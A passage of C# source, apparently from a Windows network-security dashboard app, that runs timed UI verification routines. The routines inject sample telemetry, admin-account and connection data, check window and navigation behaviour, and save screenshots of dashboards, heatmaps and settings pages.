                    krRep.GraphNodes.Add(new ForensicGraphNode { Id = "p_0", Kind = "Ancestor", Tier = 0, Pid = 4120, Callout = "SOURCE / PARENT PROCESS", Title = "explorer.exe (PID 4120)", Subtitle = "Windows Desktop Shell", DetailLine1 = @"Exe: C:\Windows\explorer.exe" });
                    krRep.GraphNodes.Add(new ForensicGraphNode { Id = "t_0", Kind = "Target", Tier = 1, Pid = 6388, Callout = "INVESTIGATED PROCESS", Title = "msedge.exe (PID 6388 · Running)", Subtitle = "Signed · Microsoft Corporation", DetailLine1 = @"Exe: C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" });
                    krRep.GraphNodes.Add(new ForensicGraphNode { Id = "w_kr", Kind = "Website", Tier = 3, Callout = "WEBSITE ACCESSED", Title = "Website: portal.seoul-cloud.example.kr", Subtitle = "Seoul Cloud Analytics Portal", TargetDomain = "portal.seoul-cloud.example.kr", CountryCode = "KR", CountryName = "South Korea" });
                    krRep.GraphNodes.Add(new ForensicGraphNode { Id = "n_kr", Kind = "NetAllowed", Tier = 5, Callout = "NETWORK CONNECTION", Title = "Endpoint: portal.seoul-cloud.example.kr (198.51.100.74:443)", Subtitle = "HTTPS TLS 1.3 · Established", TargetDomain = "portal.seoul-cloud.example.kr", TargetIp = "198.51.100.74", CountryCode = "KR", CountryName = "South Korea" });
                    krRep.GraphNodes.Add(new ForensicGraphNode { Id = "n_de", Kind = "NetAllowed", Tier = 5, Callout = "NETWORK CONNECTION", Title = "Endpoint: cdn-mirror.eu.example.de (198.51.100.88:443)", Subtitle = "HTTPS TLS 1.3 · Logged", TargetDomain = "cdn-mirror.eu.example.de", TargetIp = "198.51.100.88", CountryCode = "DE", CountryName = "Germany" });
                    krRep.GraphNodes.Add(new ForensicGraphNode { Id = "n_blk_ru", Kind = "NetBlocked", Tier = 5, Callout = "BLOCKED DESTINATION", Title = "BLOCKED: rtb-beacon.example.ru (203.0.113.63:443)", Subtitle = "WFP GeoIP + TLD Block", TargetDomain = "rtb-beacon.example.ru", TargetIp = "203.0.113.63", CountryCode = "RU", CountryName = "Russia" });
                    krRep.GraphEdges.Add(new ForensicGraphEdge { FromId = "p_0", ToId = "t_0", Label = "SpawnedProcess", IsSpine = true });
                    krRep.GraphEdges.Add(new ForensicGraphEdge { FromId = "t_0", ToId = "w_kr", Label = "VisitedWebsite" });
                    krRep.GraphEdges.Add(new ForensicGraphEdge { FromId = "w_kr", ToId = "n_kr", Label = "HTTPS (443)" });
                    krRep.GraphEdges.Add(new ForensicGraphEdge { FromId = "t_0", ToId = "n_de", Label = "NetworkConnection" });
                    krRep.GraphEdges.Add(new ForensicGraphEdge { FromId = "t_0", ToId = "n_blk_ru", Label = "BlockedCallout", IsBlocked = true, IsDashed = true });

                    win.SelectTab(5);
                    if (win.ForensicsSubTabButtons != null && win.ForensicsSubTabButtons.Length > 0 && win.ForensicsSubTabButtons[0] != null)
                    {
                        win.ForensicsSubTabButtons[0].RaiseEvent(new RoutedEventArgs(System.Windows.Controls.Primitives.ButtonBase.ClickEvent));
                    }
                    if (win.ForensicsWorkspace != null)
                    {
                        if (win.ForensicsWorkspace.IsRightDockVisible) win.ForensicsWorkspace.ToggleRightDock();
                        win.ForensicsWorkspace.ApplyReport(krRep);
                    }
                }
                else if (step == 4)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "92-v653-traffic-cards-kr-flag-country.png"));
                    // 4) Policies -> Countries / Territories table showing real flags to the left of every country's name!
                    win.SelectTab(3);
                }
                else if (step == 5)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "93-v653-policies-countries-table-flags.png"));
                    t.Stop();
                    win.ForceShutdownCleanly();
                }
            };
            t.Start();
        }

        private static void RunQuickV660VisualCapture(MainWidgetWindow win, string outDir)
        {
            DispatcherTimer t = new DispatcherTimer(DispatcherPriority.ApplicationIdle, win.Dispatcher);
            int step = 0;
            TelemetrySnapshot showcase = BuildNeutralVerificationSnapshot(win);
            t.Interval = TimeSpan.FromMilliseconds(260);
            t.Tick += delegate
            {
                step++;
                if (step == 1)
                {
                    win.Width = 1560;
                    win.Height = 920;
                    win.InjectVerificationSampleSnapshot(showcase);
                    if (win.MandatoryAuthOverlay != null) win.MandatoryAuthOverlay.Visibility = Visibility.Collapsed;

                    List<string> allPermIds = new List<string>();
                    IList<PermissionDescriptor> allDescs = PermissionCatalog.GetAll();
                    for (int pi = 0; pi < allDescs.Count; pi++) allPermIds.Add(allDescs[pi].PermissionId);

                    SubscriptionAdminOverviewDto adminOv = new SubscriptionAdminOverviewDto
                    {
                        ActiveCaller = new ActiveAccountContextDto
                        {
                            IsAuthenticated = true,
                            AccountId = "ACC-SUPER-01",
                            Username = "owner.superadmin",
                            DisplayName = "Platform Owner / Super Admin",
                            Role = SubscriptionRoles.SuperAdmin,
                            PlanTierLevel = 3,
                            PlanDisplayName = "Tier 3 — Enterprise",
                            SubscriptionId = "SUB-ENT-01",
                            SubscriptionBillingState = "ACTIVE",
                            BillingCycle = "ANNUAL",
                            PaidThroughUtcIso = "2027-12-31T00:00:00Z",
                            CanOpenAdminConsole = true,
                            MfaEnabled = true,
                            AllowedPermissionIds = allPermIds
                        },
                        SeatUsage = new SeatUsageSummaryDto
                        {
                            PlanTierLevel = 3,
                            PlanDisplayName = "ENTERPRISE (Tier 3 · CNSA 2.0 PQC)",
                            ActiveSuperAdmins = 1,
                            MaxSuperAdmins = -1,
                            ActiveAdmins = 2,
                            MaxAdmins = -1,
                            ActiveStandardUsers = 4,
                            MaxStandardUsers = -1,
                            TotalOccupiedAndReservedSeats = 7,
                            MaxTotalSeats = -1
                        },
                        Accounts = new List<SubscriptionAccountRecord>
                        {
                            new SubscriptionAccountRecord { AccountId = "ACC-SUPER-01", Username = "owner.superadmin", DisplayName = "Owner Super Admin", Role = SubscriptionRoles.SuperAdmin, Status = "ACTIVE", MfaEnabled = true, MfaRequired = true },
                            new SubscriptionAccountRecord { AccountId = "ACC-ADM-01", Username = "secops.admin", DisplayName = "SecOps Admin", Role = SubscriptionRoles.Admin, Status = "ACTIVE", MfaEnabled = true, MfaRequired = true }
                        },
                        AuthorizedAccountsSection = true,
                        AuthorizedPermissionsSection = true,
                        AuthorizedSessionsSection = true,
                        AuthorizedSecuritySection = true,
                        AuthorizedBillingSection = true,
                        AuthorizedAuditSection = true,
                        AuthorizedLoggingSection = true,
                        AuthorizedPlatformOwnerSection = false
                    };
                    win.ApplyActiveAccountContextToUi(adminOv.ActiveCaller);
                    if (win.AdminMainWorkspace != null)
                    {
                        win.AdminMainWorkspace.ApplyOverview(adminOv);
                        SoftwareLogsOverviewReport realDiskLogs = null;
                        IpcResponse liveLogs = LocalIpcClient.TrySend(new IpcRequest
                        {
                            Command = "GET_SOFTWARE_LOGS",
                            Key = "winsecurepc-app.log",
                            Minutes = 200
                        }, 2000);
                        if (liveLogs != null && liveLogs.Ok && liveLogs.SoftwareLogsReport != null && liveLogs.SoftwareLogsReport.Streams != null && liveLogs.SoftwareLogsReport.Streams.Count > 0)
                        {
                            realDiskLogs = liveLogs.SoftwareLogsReport;
                        }
                        else
                        {
                            string exeDirLoc = Path.GetDirectoryName(Assembly.GetExecutingAssembly().Location);
                            string rootDirLoc = ResolveProjectBaseDir(exeDirLoc);
                            using (EventLogStore roStore = new EventLogStore(Path.Combine(rootDirLoc, "logs"), Path.Combine(rootDirLoc, "data")))
                            {
                                realDiskLogs = roStore.GetSoftwareLogsReport("winsecurepc-app.log", 120);
                            }
                            string ckptFile = Path.Combine(rootDirLoc, "data", "pqc-checkpoints.jsonl");
                            long ckptActive = File.Exists(ckptFile) ? (new FileInfo(ckptFile).Length) : 0L;
                            int ckptArchCnt = 0;
                            long ckptArchBytes = 0L;
                            if (Directory.Exists(Path.Combine(rootDirLoc, "data")))
                            {
                                string[] ckptArchs = Directory.GetFiles(Path.Combine(rootDirLoc, "data"), "pqc-checkpoints.jsonl.*.gz");
                                ckptArchCnt = ckptArchs.Length;
                                for (int ci = 0; ci < ckptArchs.Length; ci++)
                                {
                                    try { ckptArchBytes += new FileInfo(ckptArchs[ci]).Length; } catch { }
                                }
                            }
                            realDiskLogs.PqcCheckpointStream = new SoftwareLogStreamInfo
                            {
                                FileName = "pqc-checkpoints.jsonl",
                                Title = "PQC SHA-512 Audit Chain",
                                Description = "Dual-PQC signed (ML-DSA-87 + SLH-DSA-SHA2-256f) SHA-512 hash-chained checkpoints with signed anchor rollover.",
                                ActiveBytes = ckptActive,
                                ActiveSizeText = EventLogStore.FormatBytesCompactStatic(ckptActive),
                                ArchiveCount = ckptArchCnt,
                                ArchiveBytes = ckptArchBytes,
                                ArchiveSummaryText = string.Format(System.Globalization.CultureInfo.InvariantCulture, "{0} archive(s) ({1})", ckptArchCnt, EventLogStore.FormatBytesCompactStatic(ckptArchBytes)),
                                UpdatedLocalText = File.Exists(ckptFile) ? ("Updated " + new FileInfo(ckptFile).LastWriteTime.ToString("yyyy-MM-dd HH:mm")) : "Ready",
                                GovernanceBadgeText = File.Exists(Path.Combine(rootDirLoc, "data", "pqc-checkpoints.anchor.json")) ? "Anchored · Streaming O(1)" : "Genesis · Streaming O(1)"
                            };
                        }
                        if (realDiskLogs != null)
                        {
                            win.AdminMainWorkspace.ApplyLoggingGovernanceReport(realDiskLogs);
                        }
                        win.SelectTab(14);
                        win.AdminMainWorkspace.SelectSection(4);
                    }
                    win.UpdateLayout();
                }
                else if (step == 2)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "75-v660-admin-logging-pqc-pfs-governance.png"));
                    win.Width = 1280;
                    win.Height = 840;
                    win.UpdateLayout();
                }
                else if (step == 3)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "76-v660-admin-logging-pqc-pfs-compact-1280.png"));
                    if (win.AdminMainWorkspace != null)
                    {
                        win.AdminMainWorkspace.SelectSection(0);
                    }
                    win.UpdateLayout();
                }
                else if (step == 4)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "77-v660-admin-accounts-tab-switch.png"));
                    t.Stop();
                    win.ForceShutdownCleanly();
                }
            };
            t.Start();
        }

        private static void RunQuickV661VisualCapture(MainWidgetWindow win, string outDir)
        {
            DispatcherTimer t = new DispatcherTimer(DispatcherPriority.ApplicationIdle, win.Dispatcher);
            int step = 0;
            TelemetrySnapshot showcase = BuildNeutralVerificationSnapshot(win);
            // Neutral OPSEC-safe non-DC host origin ("Denver, CO") to verify true host origin & state alignment without personal telemetry
            showcase.PublicIp = "198.51.100.42";
            showcase.PublicCity = "Denver";
            showcase.PublicRegion = "Colorado";
            showcase.PublicRegionCode = "CO";
            showcase.PublicCountryCode = "US";
            showcase.PublicCountryName = "United States";

            // Add realistic multi-state US + international website/hosted-domain flows (including IPv6 + IPv4)
            string nowIso = DateTime.UtcNow.ToString("o");
            showcase.ActiveConnections.Clear();
            showcase.ActiveConnections.Add(new ConnectionRecord { Key = "G1", TimestampUtcIso = nowIso, ProcessId = 4120, ProcessDisplay = "msedge.exe", Protocol = "TCP", LocalEndpoint = "192.0.2.15:52101", RemoteIp = "142.250.191.78", RemotePort = 443, Domain = "www.google.com", CountryCode = "US", CountryName = "United States", Verdict = "ALLOWED", Direction = "OUT", State = "ESTABLISHED" });
            showcase.ActiveConnections.Add(new ConnectionRecord { Key = "G2", TimestampUtcIso = nowIso, ProcessId = 4120, ProcessDisplay = "msedge.exe", Protocol = "TCP", LocalEndpoint = "192.0.2.15:52102", RemoteIp = "140.82.112.4", RemotePort = 443, Domain = "github.com", CountryCode = "US", CountryName = "United States", Verdict = "ALLOWED", Direction = "OUT", State = "ESTABLISHED" });
            showcase.ActiveConnections.Add(new ConnectionRecord { Key = "G3", TimestampUtcIso = nowIso, ProcessId = 5180, ProcessDisplay = "Teams.exe", Protocol = "TCP", LocalEndpoint = "192.0.2.15:52103", RemoteIp = "20.190.159.4", RemotePort = 443, Domain = "login.microsoftonline.com", CountryCode = "US", CountryName = "United States", Verdict = "ALLOWED", Direction = "OUT", State = "ESTABLISHED" });
            showcase.ActiveConnections.Add(new ConnectionRecord { Key = "G4", TimestampUtcIso = nowIso, ProcessId = 4120, ProcessDisplay = "msedge.exe", Protocol = "TCP", LocalEndpoint = "192.0.2.15:52104", RemoteIp = "52.94.236.248", RemotePort = 443, Domain = "aws.amazon.com", CountryCode = "US", CountryName = "United States", Verdict = "ALLOWED", Direction = "OUT", State = "ESTABLISHED" });
            showcase.ActiveConnections.Add(new ConnectionRecord { Key = "G5", TimestampUtcIso = nowIso, ProcessId = 6210, ProcessDisplay = "curl.exe", Protocol = "TCP", LocalEndpoint = "192.0.2.15:52105", RemoteIp = "104.16.132.229", RemotePort = 443, Domain = "cloudflare.com", CountryCode = "US", CountryName = "United States", Verdict = "ALLOWED", Direction = "OUT", State = "ESTABLISHED" });
            showcase.ActiveConnections.Add(new ConnectionRecord { Key = "G6", TimestampUtcIso = nowIso, ProcessId = 6210, ProcessDisplay = "python.exe", Protocol = "TCP", LocalEndpoint = "192.0.2.15:52106", RemoteIp = "185.199.108.153", RemotePort = 443, Domain = "eu-relay.hetzner.de", CountryCode = "DE", CountryName = "Germany", Verdict = "MONITOR", Direction = "OUT", State = "ESTABLISHED" });

            ForensicTransferQueryReport sampleTransfers = BuildSampleForensicTransferReport();
            ForensicHeatmapReport sampleHeatmaps = ForensicHeatmapEngine.BuildFromRecords(
                sampleTransfers,
                showcase.ActiveConnections,
                showcase.RecentBlockedEvents,
                null,
                showcase.Policy,
                false);
            double hLon, hLat;
            string hLbl;
            if (GeoIpCityDatabase.TryResolveHostOriginFromSnapshot(showcase, out hLon, out hLat, out hLbl))
            {
                sampleHeatmaps.HasHostOrigin = true;
                sampleHeatmaps.HostOriginLongitude = hLon;
                sampleHeatmaps.HostOriginLatitude = hLat;
                sampleHeatmaps.HostOriginLabel = hLbl;
            }

            List<string> allPermIds = new List<string>();
            IList<PermissionDescriptor> allDescs = PermissionCatalog.GetAll();
            for (int pi = 0; pi < allDescs.Count; pi++) allPermIds.Add(allDescs[pi].PermissionId);
            ActiveAccountContextDto callerCtx = new ActiveAccountContextDto
            {
                IsAuthenticated = true,
                AccountId = "ACC-SUPER-01",
                Username = "owner.superadmin",
                DisplayName = "Owner Super Admin",
                Role = SubscriptionRoles.SuperAdmin,
                PlanTierLevel = 3,
                PlanDisplayName = "Tier 3 — Enterprise",
                SubscriptionId = "SUB-ENT-01",
                SubscriptionBillingState = "ACTIVE",
                CanOpenAdminConsole = true,
                MfaEnabled = true,
                AllowedPermissionIds = allPermIds
            };

            t.Interval = TimeSpan.FromMilliseconds(280);
            t.Tick += delegate
            {
                step++;
                if (step == 1)
                {
                    win.Width = 1560;
                    win.Height = 920;
                    win.ApplyActiveAccountContextToUi(callerCtx);
                    win.InjectVerificationSampleSnapshot(showcase);
                    win.InjectForensicHeatmapsShowcaseReport(sampleHeatmaps, true);
                    win.InjectExecutiveDashboardShowcaseData(showcase, sampleTransfers, sampleHeatmaps, BuildSampleV500ThreatVaultOverview(), true);
                    if (win.MandatoryAuthOverlay != null) win.MandatoryAuthOverlay.Visibility = Visibility.Collapsed;
                    win.SelectTab(13); // Main Dashboard
                    if (win.ExecutiveDashboardWorkspace != null && win.ExecutiveDashboardWorkspace.WorldGlobeForVerify != null)
                    {
                        win.ExecutiveDashboardWorkspace.WorldGlobeForVerify.FocusOnCoordinates(-97.5, 38.5, 2.35);
                    }
                    win.UpdateLayout();
                }
                else if (step == 2)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "78-v661-dashboard-globe-us-states-aligned.png"));
                    win.SelectTab(5);
                    win.SwitchTrafficAnalysisSubView(3, false);
                    if (win.ForensicHeatmapsWorkspace != null)
                    {
                        win.ForensicHeatmapsWorkspace.SelectHeatmapMode(0);
                        if (win.ForensicHeatmapsWorkspace.WorldGlobeForVerify != null)
                        {
                            if (!win.ForensicHeatmapsWorkspace.WorldGlobeForVerify.IsFullPageExpanded &&
                                win.ForensicHeatmapsWorkspace.WorldGlobeForVerify.OnToggleFullPageRequested != null)
                            {
                                win.ForensicHeatmapsWorkspace.WorldGlobeForVerify.OnToggleFullPageRequested();
                            }
                            win.ForensicHeatmapsWorkspace.WorldGlobeForVerify.FocusOnCoordinates(-104.0, 38.5, 3.6);
                        }
                    }
                    win.UpdateLayout();
                }
                else if (step == 3)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "79-v661-world-heatmap-fullpage-rotated-zoomed.png"));
                    if (win.ForensicHeatmapsWorkspace != null && win.ForensicHeatmapsWorkspace.WorldGlobeForVerify != null)
                    {
                        win.ForensicHeatmapsWorkspace.WorldGlobeForVerify.FocusOnCoordinates(-77.5, 39.2, 8.5);
                    }
                    win.UpdateLayout();
                }
                else if (step == 4)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "80-v661-world-heatmap-highzoom-8x-stress.png"));
                    t.Stop();
                    win.ForceShutdownCleanly();
                }
            };
            t.Start();
        }

        private static void RunQuickV664VisualCapture(MainWidgetWindow win, string outDir)
        {
            DispatcherTimer t = new DispatcherTimer(DispatcherPriority.ApplicationIdle, win.Dispatcher);
            int step = 0;
            TelemetrySnapshot showcase = BuildNeutralVerificationSnapshot(win);
            showcase.PublicIp = "198.51.100.42";
            showcase.PublicCity = "Denver";
            showcase.PublicRegion = "Colorado";
            showcase.PublicRegionCode = "CO";
            showcase.PublicCountryCode = "US";
            showcase.PublicCountryName = "United States";

            List<string> allPermIds = new List<string>();
            IList<PermissionDescriptor> allDescs = PermissionCatalog.GetAll();
            for (int pi = 0; pi < allDescs.Count; pi++) allPermIds.Add(allDescs[pi].PermissionId);
            ActiveAccountContextDto callerCtx = new ActiveAccountContextDto
            {
                IsAuthenticated = true,
                AccountId = "ACC-SUPER-01",
                Username = "owner.superadmin",
                DisplayName = "Owner Super Admin",
                Role = SubscriptionRoles.SuperAdmin,
                PlanTierLevel = 3,
                PlanDisplayName = "Tier 3 — Enterprise",
                SubscriptionId = "SUB-ENT-01",
                SubscriptionBillingState = "ACTIVE",
                CanOpenAdminConsole = true,
                MfaEnabled = true,
                AllowedPermissionIds = allPermIds
            };

            t.Interval = TimeSpan.FromMilliseconds(260);
            t.Tick += delegate
            {
                step++;
                if (step == 1)
                {
                    // 1) Settings sub-page banner order (Accounts, Threat Vault, LLM first; Display/Colors/Sidebar on far right),
                    //    renamed "LLM" & "Sidebar", Left/Right toggle button, 8 alignment/distribution buttons, and 1px Side Padding!
                    win.ApplyActiveAccountContextToUi(callerCtx);
                    win.InjectVerificationSampleSnapshot(showcase);
                    if (win.MandatoryAuthOverlay != null) win.MandatoryAuthOverlay.Visibility = Visibility.Collapsed;
                    win.SyncCompactAuthWindowMode(false);
                    win.EnsureFullScreenAfterLogin();
                    UserDisplaySettings.UpdateAndPersist(delegate(UserDisplaySettings s)
                    {
                        s.SidebarDockSide = "left";
                        s.GetLeftSidebarSection(0).ButtonPadX = 1.0;
                    });
                    win.SelectTab(10); // Settings
                    if (win.SettingsWorkspace != null)
                    {
                        win.SettingsWorkspace.SwitchSubPage(7); // Sidebar Customizer
                        if (win.SettingsWorkspace.LeftSidebarEditor != null)
                        {
                            win.SettingsWorkspace.LeftSidebarEditor.SyncFromSettings();
                        }
                    }
                    win.ApplyLeftSidebarSectionStyles();
                    win.UpdateLayout();
                }
                else if (step == 2)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "88-v664-settings-subtabs-order-and-sidebar-1px-pad.png"));

                    // 2) Switch Sidebar to Right side + Distribute Horizontally + Distribute Vertically across Section 1 (and Box/Top/Bottom on Sec 2 & 3)
                    UserDisplaySettings.UpdateAndPersist(delegate(UserDisplaySettings s)
                    {
                        s.SidebarDockSide = "right";
                        LeftSidebarSectionStyleConfig s0 = s.GetLeftSidebarSection(0);
                        s0.TextAlignmentMode = "distribute_h";
                        s0.VerticalAlignmentMode = "distribute_v";
                        s0.ButtonPadX = 1.0;

                        LeftSidebarSectionStyleConfig s1 = s.GetLeftSidebarSection(1);
                        s1.TextAlignmentMode = "center";
                        s1.VerticalAlignmentMode = "top";
                        s1.ButtonMinHeightPx = 40.0;
                        s1.EnableBox = true;
                        s1.BoxSelectedOnly = false;

                        LeftSidebarSectionStyleConfig s2 = s.GetLeftSidebarSection(2);
                        s2.TextAlignmentMode = "right";
                        s2.VerticalAlignmentMode = "bottom";
                        s2.ButtonMinHeightPx = 40.0;
                        s2.EnableBox = true;
                        s2.BoxSelectedOnly = false;
                    });
                    if (win.SettingsWorkspace != null && win.SettingsWorkspace.LeftSidebarEditor != null)
                    {
                        win.SettingsWorkspace.LeftSidebarEditor.SyncFromSettings();
                    }
                    win.ApplyLeftSidebarSectionStyles();
                    win.UpdateLayout();
                }
                else if (step == 3)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "89-v664-right-sidebar-distribute-horiz-vert.png"));

                    // 3) Full Screen Dashboard view (with clean default Left Sidebar restored)
                    UserDisplaySettings.UpdateAndPersist(delegate(UserDisplaySettings s)
                    {
                        s.SidebarDockSide = "left";
                        s.LeftSidebarSections = UserDisplaySettings.BuildDefaultLeftSidebarSections();
                    });
                    win.ApplyLeftSidebarSectionStyles();
                    win.SelectTab(13); // Dashboard
                    win.UpdateLayout();
                }
                else if (step == 4)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "90-v664-post-login-default-fullscreen-dashboard.png"));
                    t.Stop();
                    win.ForceShutdownCleanly();
                }
            };
            t.Start();
        }

        private static void RunQuickV665VisualCapture(MainWidgetWindow win, string outDir)
        {
            DispatcherTimer t = new DispatcherTimer(DispatcherPriority.ApplicationIdle, win.Dispatcher);
            int step = 0;
            TelemetrySnapshot showcase = BuildNeutralVerificationSnapshot(win);
            win.InjectVerificationSampleSnapshot(showcase);
            LiveMapPopoutWindow verifyPopMap = null;

            t.Interval = TimeSpan.FromMilliseconds(240);
            t.Tick += delegate
            {
                step++;
                if (step == 1)
                {
                    // Open attached LiveMapPopoutWindow at custom position/size, then Minimize MainWidgetWindow to Always-on-Top Locked HUD Banner
                    verifyPopMap = new LiveMapPopoutWindow(
                        AppDomain.CurrentDomain.BaseDirectory,
                        "Forensics — Live Pop-Out Screen (Parked on Minimize · Restored at 180,120 960x620)",
                        null,
                        new System.Windows.Controls.Border
                        {
                            Background = WidgetTheme.BrushCardBg,
                            Padding = new Thickness(18),
                            Child = WidgetTheme.MakeSingleLineText(
                                "Attached Secondary Screen — Restored in Exact Original Position (180, 120) & Size (960 x 620) After Unlock",
                                13.5,
                                FontWeights.SemiBold,
                                WidgetTheme.BrushEmerald,
                                WidgetTheme.FontUi)
                        },
                        null,
                        null,
                        false);
                    verifyPopMap.WindowStartupLocation = WindowStartupLocation.Manual;
                    verifyPopMap.Left = 180.0;
                    verifyPopMap.Top = 120.0;
                    verifyPopMap.Width = 960.0;
                    verifyPopMap.Height = 620.0;
                    verifyPopMap.Show();
                    verifyPopMap.UpdateLayout();

                    win.MinimizeToAlwaysOnTopBanner();
                    win.UpdateLayout();
                }
                else if (step == 2)
                {
                    if (verifyPopMap == null || verifyPopMap.IsVisible || win.ParkedSecondaryWindowCountForVerify != 1)
                    {
                        throw new InvalidOperationException("Attached screen must be hidden & parked when main dashboard is minimized!");
                    }
                    win.SaveRenderedPng(Path.Combine(outDir, "91-v665-minimized-hud-banner-attached-screens-parked.png"));

                    // Restore parked screen on unlock & capture its exact 960x620 restored window
                    win.ExpandToMainWindow();
                    win.RestoreParkedSecondaryWindowsAfterUnlock();
                    win.UpdateLayout();
                }
                else if (step == 3)
                {
                    if (verifyPopMap == null || !verifyPopMap.IsVisible ||
                        Math.Abs(verifyPopMap.Left - 180.0) > 1.5 || Math.Abs(verifyPopMap.Top - 120.0) > 1.5 ||
                        Math.Abs(verifyPopMap.Width - 960.0) > 1.5 || Math.Abs(verifyPopMap.Height - 620.0) > 1.5)
                    {
                        throw new InvalidOperationException("Parked attached screen did not restore to exact (180,120 960x620) bounds!");
                    }
                    verifyPopMap.SaveRenderedPng(Path.Combine(outDir, "92-v665-restored-attached-screen-exact-bounds.png"));

                    // Close main window to System Tray -> closes attached screens and locks console; reopening from tray displays compact 3D glow login gate
                    win.SetShowcaseServiceModeForVerification(false);
                    win.HideToSystemTray();
                    if (MainWidgetWindow.IsWindowHwndAlive(verifyPopMap) || verifyPopMap.IsVisible || LiveMapPopoutWindow.OpenCount != 0)
                    {
                        throw new InvalidOperationException("HideToSystemTray must close all attached secondary screens!");
                    }
                    win.ExpandToMainWindow();
                    if (win.MandatoryAuthOverlay != null)
                    {
                        win.MandatoryAuthOverlay.ConfigureShowcaseLoginAndRecoveryPreview();
                        win.MandatoryAuthOverlay.SelectAuthTab(0);
                        win.MandatoryAuthOverlay.Visibility = Visibility.Visible;
                    }
                    win.SyncCompactAuthWindowMode(true);
                    win.UpdateLayout();
                }
                else if (step == 4)
                {
                    if (win.BannerRootVisibilityForVerify != Visibility.Collapsed ||
                        win.ExpandedRootVisibilityForVerify != Visibility.Visible ||
                        win.MandatoryAuthOverlay == null ||
                        !win.MandatoryAuthOverlay.IsVisible)
                    {
                        throw new InvalidOperationException("Compact Login Screen must hide _bannerRoot and show _expandedRoot + MandatoryAuthOverlay!");
                    }
                    win.SaveRenderedPng(Path.Combine(outDir, "93-v669-reopened-from-minimize-or-tray-login-visible.png"));
                    t.Stop();
                    win.ForceShutdownCleanly();
                }
            };
            t.Start();
        }

        private static void RunQuickV666VisualCapture(MainWidgetWindow win, string outDir)
        {
            DispatcherTimer t = new DispatcherTimer(DispatcherPriority.ApplicationIdle, win.Dispatcher);
            int step = 0;
            TelemetrySnapshot showcase = BuildNeutralVerificationSnapshot(win);
            List<ConnectionRecord> sampleLogs = BuildNeutralSearchRows(showcase);
            DateTime eLocal = new DateTime(2026, 12, 18, 18, 30, 0, DateTimeKind.Local);
            DateTime sLocal = eLocal.AddHours(-12);
            ForensicTransferQueryReport sampleTransfers = BuildSampleForensicTransferReport();
            ForensicHeatmapReport sampleHeatmaps = ForensicHeatmapEngine.BuildFromRecords(
                sampleTransfers,
                showcase.ActiveConnections,
                showcase.RecentBlockedEvents,
                null,
                showcase.Policy,
                false);

            t.Interval = TimeSpan.FromMilliseconds(240);
            t.Tick += delegate
            {
                step++;
                if (step == 1)
                {
                    win.EnsureFullScreenAfterLogin();
                    win.InjectVerificationSampleSnapshot(showcase);
                    win.SetLoggingShowcaseRows(sampleLogs, sLocal, eLocal, true);
                    win.InjectForensicHeatmapsShowcaseReport(sampleHeatmaps, true);
                    win.InjectExecutiveDashboardShowcaseData(showcase, sampleTransfers, sampleHeatmaps, BuildSampleV500ThreatVaultOverview(), true);
                    if (win.MandatoryAuthOverlay != null) win.MandatoryAuthOverlay.Visibility = Visibility.Collapsed;
                    win.SelectTab(13); // Dashboard
                    if (win.ExecutiveDashboardWorkspace != null && !win.ExecutiveDashboardWorkspace.IsWorldGlobeFullPage)
                    {
                        win.ExecutiveDashboardWorkspace.ToggleDashboardWorldGlobeFullPage();
                    }
                    win.UpdateLayout();
                }
                else if (step == 2)
                {
                    if (win.ExecutiveDashboardWorkspace == null || !win.ExecutiveDashboardWorkspace.IsWorldGlobeFullPage)
                    {
                        throw new InvalidOperationException("Dashboard World Globe must be in Full Page mode!");
                    }
                    win.SaveRenderedPng(Path.Combine(outDir, "94-v666-dashboard-world-globe-fullpage.png"));

                    // Simulate the exact bug sequence: double-click exits Full Page on MouseDown, then orphan MouseLeftButtonUp
                    // lands on the newly exposed right-side 'PROCESS & SERVICE FLOW MAP' bodyHost!
                    win.ExecutiveDashboardWorkspace.ToggleDashboardWorldGlobeFullPage();
                    win.UpdateLayout();
                    System.Windows.Controls.Grid flowBody = win.ExecutiveDashboardWorkspace.GetPanelBodyHostForVerify("process_flow");
                    if (flowBody == null)
                    {
                        throw new InvalidOperationException("process_flow bodyHost missing!");
                    }
                    System.Windows.Input.MouseButtonEventArgs orphanUp = new System.Windows.Input.MouseButtonEventArgs(
                        System.Windows.Input.Mouse.PrimaryDevice,
                        Environment.TickCount,
                        System.Windows.Input.MouseButton.Left);
                    orphanUp.RoutedEvent = UIElement.MouseLeftButtonUpEvent;
                    orphanUp.Source = flowBody;
                    flowBody.RaiseEvent(orphanUp);
                    win.UpdateLayout();

                    if (win.ActiveTabIndex != 13 || win.ExecutiveDashboardWorkspace.IsWorldGlobeFullPage)
                    {
                        throw new InvalidOperationException("Double-click exit from Fullscreen Dashboard Map leaked MouseLeftButtonUp and navigated away from Dashboard (ActiveTabIndex=" + win.ActiveTabIndex + ")!");
                    }
                }
                else if (step == 3)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "95-v666-dashboard-clean-return-after-fullscreen-doubleclick.png"));
                    t.Stop();
                    win.ForceShutdownCleanly();
                }
            };
            t.Start();
        }

        private static void RunQuickV667VisualCapture(MainWidgetWindow win, string outDir)
        {
            DispatcherTimer t = new DispatcherTimer(DispatcherPriority.ApplicationIdle, win.Dispatcher);
            int step = 0;
            TelemetrySnapshot showcase = BuildNeutralVerificationSnapshot(win);
            List<ConnectionRecord> sampleLogs = BuildNeutralSearchRows(showcase);
            DateTime eLocal = new DateTime(2026, 12, 18, 18, 30, 0, DateTimeKind.Local);
            DateTime sLocal = eLocal.AddHours(-12);
            ForensicTransferQueryReport sampleTransfers = BuildSampleForensicTransferReport();
            ForensicHeatmapReport sampleHeatmaps = ForensicHeatmapEngine.BuildFromRecords(
                sampleTransfers,
                showcase.ActiveConnections,
                showcase.RecentBlockedEvents,
                null,
                showcase.Policy,
                false);

            t.Interval = TimeSpan.FromMilliseconds(240);
            t.Tick += delegate
            {
                step++;
                if (step == 1)
                {
                    win.EnsureFullScreenAfterLogin();
                    win.InjectVerificationSampleSnapshot(showcase);
